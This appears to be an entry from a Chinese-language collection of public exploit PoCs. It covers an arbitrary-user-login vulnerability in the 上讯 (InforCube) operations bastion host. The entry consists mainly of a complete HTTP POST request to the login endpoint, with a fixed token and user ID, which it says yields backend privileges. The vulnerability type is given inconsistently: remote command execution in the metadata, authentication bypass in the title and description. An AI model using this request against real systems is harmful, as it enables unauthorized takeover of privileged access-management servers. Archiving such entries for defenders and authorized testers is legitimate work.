---
title: 上讯运维堡垒机 login 接口任意用户登录
cve: ''
severity: 高危
type: 远程命令执行
vendor: ''
product: 上讯运维堡垒机
published: '2024-08-09'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7894.html
biupoc_url: https://poc.biu.life/ti/rRIaqCLqBdF7BZ2jS9cA9yW7DfGW_tOdhNBAyg9XVDH6l24M986Ddv-5w-XRcuz6OaGWEQcjicVb4i9lcAWm7LOlnKwwe7Yp2hjc2f6FGQ
references:
- https://www.ddpoc.com/DVB-2024-7894.html
---

# 上讯运维堡垒机 login 接口任意用户登录

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rRIaqCLqBdF7BZ2jS9cA9yW7DfGW_tOdhNBAyg9XVDH6l24M986Ddv-5w-XRcuz6OaGWEQcjicVb4i9lcAWm7LOlnKwwe7Yp2hjc2f6FGQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程命令执行
- **影响产品**：上讯运维堡垒机
- **收录日期**：2024-08-09
- **PoC 状态**：Public

## 描述

上讯信息自主品牌lnforCube智能运维安全管理平台是以ITSM2.0为基准，将行业内新兴的DevSecOps、AIOps和BiModallT等技术理念与信息安全结合而形成的平台型产品， 包括用户统一身份管理(IAM)、 资产配置管理(CMDB)、 业务综合监控(IMP)、安全运维与全面审计(SOCA)、IT流程管理(ITSM)、智能数据分析(ITDA)六大核心产品模块，为客户打造—体化、可视化、 自动化、 安全化、智能化的新—代IT管理平台。该系统存在任意用户登录，攻击者可利用该漏洞获取后台权限

## PoC

```http
POST /impgateway/login HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/57.0.2702.11 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 37
Connection: close

token=lGLYkKyLa3nxCS9zibpO2g==&user=1
```

独立文件：[`pocs/2024/2024_上讯运维堡垒机-login-接口任意用户登录.http`](../../pocs/2024/2024_上讯运维堡垒机-login-接口任意用户登录.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7894.html
